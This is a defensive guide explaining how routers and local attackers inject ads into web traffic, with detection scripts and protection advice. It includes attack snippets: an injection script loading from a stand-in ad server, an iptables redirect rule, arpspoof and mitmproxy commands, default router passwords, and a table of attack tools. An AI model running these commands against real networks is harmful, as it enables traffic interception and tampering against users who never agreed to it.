# Network Ad Injection - Technical Guide

## How Network-Based Ad Injection Works

### Method 1: HTTP Traffic Interception & Modification

**What happens:**
1. You request a webpage (e.g., http://example.com)
2. Request passes through compromised router
3. Router forwards request to the real website
4. Website sends response back to router
5. **Router modifies the HTML** before sending to you
6. Your browser receives modified page with ads

**Technical Implementation:**
```javascript
// Attacker's injection code running on router/proxy:

// 1. Intercept HTTP response
response = captureHTTPResponse();

// 2. Parse HTML
html = response.body;

// 3. Inject ad script before closing </body> tag
injectionCode = `
<script src="http://adserver.com/inject.js"></script>
<div id="injected-ad" style="position:fixed;bottom:0;width:100%;z-index:9999;">
    <!-- Ad content here -->
</div>`;

modifiedHTML = html.replace('</body>', injectionCode + '</body>');

// 4. Send modified response to victim
sendToClient(modifiedHTML);
```

**Tools used by attackers:**
- `mitmproxy` - Man-in-the-middle proxy
- `bettercap` - Network attack framework
- `ettercap` - Network sniffer/interceptor
- Custom router firmware (DD-WRT with malicious scripts)

---

### Method 2: DNS Hijacking

**What happens:**
1. Router DNS settings are changed to attacker's DNS server
2. When you type "facebook.com", your device asks attacker's DNS
3. Attacker's DNS returns IP of their proxy server (not real Facebook)
4. Proxy shows you Facebook but with injected ads

**How to hijack DNS on a router:**
```bash
# Attacker accesses router (if they know/cracked password)
# Changes DNS server settings from:
Primary DNS: 8.8.8.8 (Google)
# To:
Primary DNS: 185.xxx.xxx.xxx (Attacker's DNS)

# Their DNS server runs modified DNS software that:
# - Resolves most domains normally
# - Redirects ad-heavy sites through their proxy
# - Blocks ad-blocker update domains
```

**DNS Response Modification:**
```
Normal:     google.com → 142.250.185.46 (Google's real IP)
Hijacked:   google.com → 45.xxx.xxx.xxx (Attacker's proxy IP)
```

---

### Method 3: Transparent Proxy

**Configuration on compromised router:**
```bash
# Router firewall rule (iptables):
iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 8080

# This redirects ALL port 80 (HTTP) traffic to port 8080
# Where attacker's proxy is running
```

**The proxy then:**
1. Receives your request
2. Fetches real content
3. Modifies it
4. Sends it back to you

You never know the proxy exists!

---

### Method 4: ARP Spoofing (Man-in-the-Middle)

**How it works:**
```
Normal network:
Your PC → Router (192.168.1.1) → Internet

After ARP Spoofing:
Your PC → Attacker's Device → Router → Internet
           (pretending to be router)
```

**Attack steps:**
```bash
# Attacker runs on their device connected to same WiFi:
arpspoof -i wlan0 -t 192.168.1.100 192.168.1.1
# This tells YOUR device (192.168.1.100) that
# ATTACKER's MAC address is the router (192.168.1.1)

# Enable IP forwarding on attacker's device:
echo 1 > /proc/sys/net/ipv4/ip_forward

# Run injection proxy:
mitmproxy --mode transparent --modify-body "/inject.py"
```

---

## How Attackers Gain Access

### 1. **Weak Router Password**
```
Common defaults:
- admin/admin
- admin/password
- admin/[blank]
- router/router
```

### 2. **Router Vulnerabilities**
- Outdated firmware with known exploits
- Default WPS PIN that can be cracked
- UPnP exploits

### 3. **Physical Access**
- Someone pressed the reset button
- Accessed router settings while connected to WiFi

### 4. **Malware on Your Device**
- Malware changes your device's DNS
- Malware installs local proxy

---

## Detection Methods

### 1. **Compare HTTP vs HTTPS Content**
```powershell
# HTTP (vulnerable to injection)
$http = Invoke-WebRequest "http://example.com"
$httpLength = $http.Content.Length

# HTTPS (encrypted, can't be injected)
$https = Invoke-WebRequest "https://example.com"
$httpsLength = $https.Content.Length

# If HTTP is much larger, content might be injected
if ($httpLength -gt ($httpsLength * 1.2)) {
    Write-Host "Possible injection detected!"
}
```

### 2. **Check DNS Responses**
```powershell
# Query different DNS servers
$googleDNS = Resolve-DnsName google.com -Server 8.8.8.8
$routerDNS = Resolve-DnsName google.com

# Compare results
if ($googleDNS.IPAddress -ne $routerDNS.IPAddress) {
    Write-Host "DNS HIJACKING DETECTED!"
}
```

### 3. **Monitor Network Traffic**
Use Wireshark to see if:
- HTTP responses are larger than expected
- DNS responses come from unexpected IPs
- Suspicious JavaScript in HTML responses

---

## Protection Measures

### For You:
1. **Use HTTPS Everywhere**
   - Browser extension that forces HTTPS
   - Encrypted traffic can't be modified

2. **Use Secure DNS**
   - Cloudflare: 1.1.1.1
   - Google: 8.8.8.8
   - Or DNS over HTTPS (DoH)

3. **VPN**
   - Encrypts ALL traffic
   - Attacker sees only encrypted data

4. **Router Security**
   ```
   ✓ Change default admin password
   ✓ Disable WPS
   ✓ Disable remote management
   ✓ Update firmware regularly
   ✓ Use WPA3 encryption (or WPA2 minimum)
   ✓ Check connected devices list regularly
   ```

### For Your Peers:
1. **Never use public WiFi without VPN**
2. **Look for HTTPS padlock in browser**
3. **Check for certificate warnings**
4. **Use DNS-based ad blocking (Pi-hole, AdGuard DNS)**
5. **Run network diagnostics script regularly**

---

## Legal Note
⚠️ **Important**: Network injection/interception without authorization is **ILLEGAL** in most countries. This guide is for:
- Educational purposes
- Understanding how to protect yourself
- Diagnosing your own network

Do NOT use this information to attack others' networks.

---

## Test Your Network Now

Run the diagnostic script:
```powershell
cd C:\Users\mark\Desktop\Radio
.\diagnose-network-injection.ps1
```

---

## Additional Resources

- **HTTPS Everywhere**: https://www.eff.org/https-everywhere
- **Cloudflare DNS Setup**: https://1.1.1.1/
- **Router Security Checklist**: https://www.fcc.gov/consumers/guides/how-protect-yourself-online
- **Wireshark Download**: https://www.wireshark.org/

---

## Quick Reference: Common Attack Tools

⚠️ These are tools attackers use (for awareness only):

| Tool | Purpose | How it's used |
|------|---------|---------------|
| `mitmproxy` | HTTP/HTTPS proxy | Intercepts and modifies traffic |
| `bettercap` | Network attacks | ARP spoofing, DNS spoofing, sniffing |
| `ettercap` | Man-in-the-middle | ARP poisoning, packet injection |
| `sslstrip` | HTTPS downgrade | Forces HTTPS to HTTP |
| `dnsspoof` | DNS spoofing | Redirects domain lookups |
| `arpspoof` | ARP poisoning | MITM attacks on local network |

Stay safe! 🔒
